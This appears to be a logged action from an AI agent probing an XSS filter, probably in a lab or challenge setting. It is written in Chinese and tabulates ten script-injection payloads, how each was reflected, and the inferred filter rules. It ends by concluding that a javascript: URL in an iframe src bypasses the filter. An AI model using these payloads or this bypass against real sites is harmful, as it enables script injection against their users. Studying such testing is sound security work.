# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 10个payload差分测试完成，记录过滤规则最小模型

## Params

```json
{"@action":"output_evidence","evidence":"## 基线Payload差分测试结果\n\n| # | Payload (url参数值) | 状态码 | 响应中反射形态 | 判定 |\n|---|---|---|---|---|\n| 1 | `\u003cscript\u003ealert('XSS')\u003c/script\u003e` | 200 | `scriptalert('XSS')/script` | `\u003c\u003e` 被删除 |\n| 2 | `\u003cimg src=x onerror=alert('XSS')\u003e` | **500** | — | onerror+大写XSS触发服务端异常 |\n| 3 | `\u003csvg/onload=alert('XSS')\u003e` | 200 | `svg/onload=alert('XSS')` | `\u003c\u003e` 被删除，onload未过滤 |\n| 4 | `\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e` | 200 | `ScRiPtalert('XSS')/ScRiPt` | 大小写混合同样被删`\u003c\u003e` |\n| 5 | `\u003cimg src=x onerror=alert('Xss')\u003e` | 200 | `img src=x onerror=alert('Xss')` | 小写Xss不触发500，onerror保留 |\n| 6 | `\u003ca href=\"javascript:alert('XSS')\"\u003e` | 200 | `a href=javascript:alert('XSS')` | `\u003c\u003e` `\"` 均被删除 |\n| 7 | `\" onfocus=alert('XSS') autofocus=\"` | 200 | ` onfocus=alert('XSS') autofocus=` | `\"` 被删除，无法属性闭合 |\n| 8 | `\u003c/textarea\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e` | 200 | `/textareascriptalert('XSS')/script` | `\u003c\u003e` 被删除 |\n| 9 | `\u003cxmp\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\u003c/xmp\u003e` | 200 | `xmpscriptalert('XSS')/xmp` | `\u003c\u003e` 被删除 |\n| 10 | `\u003ciframe srcdoc=\"\u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;\"\u003e` | 200 | `iframe srcdoc=\u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;` | `\u003c\u003e` `\"` 被删除 |\n\n## 过滤规则最小模型\n\n1. **字符删除**：`\u003c`、`\u003e`、`\"` 三个字符从输入中**直接删除**（非转义），导致无法闭合标签或属性。\n2. **500触发条件**：输入同时包含 `onerror` 和 `XSS`（严格大写）时服务端抛出 500 Internal Server Error。`onload`、`onfocus` 搭配大写 `XSS` 不触发。\n3. **未过滤项**：单引号 `'`、括号 `()`、等号 `=`、冒号 `:` 均原样保留。`javascript:` 协议字符串未被拦截。\n4. **属性闭合不可行**：由于 `\"` 被删除，payload 7 的 `\" onfocus=...` 无法截断 src 属性，反射后仍停留在 src 值内部。\n\n## 关键推论\n\n- 注入上下文为 `\u003ciframe src=\"{input}\"\u003e` 且 `javascript:` 字符串未被过滤 → 直接发送 `javascript:alert('XSS')` 将使 iframe src 变为 `\"javascript:alert('XSS')\"`，浏览器会执行该 JS URL。\n- 无需闭合标签或属性，利用 iframe 自身支持 `javascript:` 协议即可。","human_readable_thought":"10个payload差分测试完成，记录过滤规则最小模型","identifier":"baseline_filter_model","next_movements":[{"content":"10个基线payload差分测试完成，过滤模型确认：\u003c\u003e\"删除，javascript:未过滤","id":"baseline_diff_test","op":"done"}]}
```

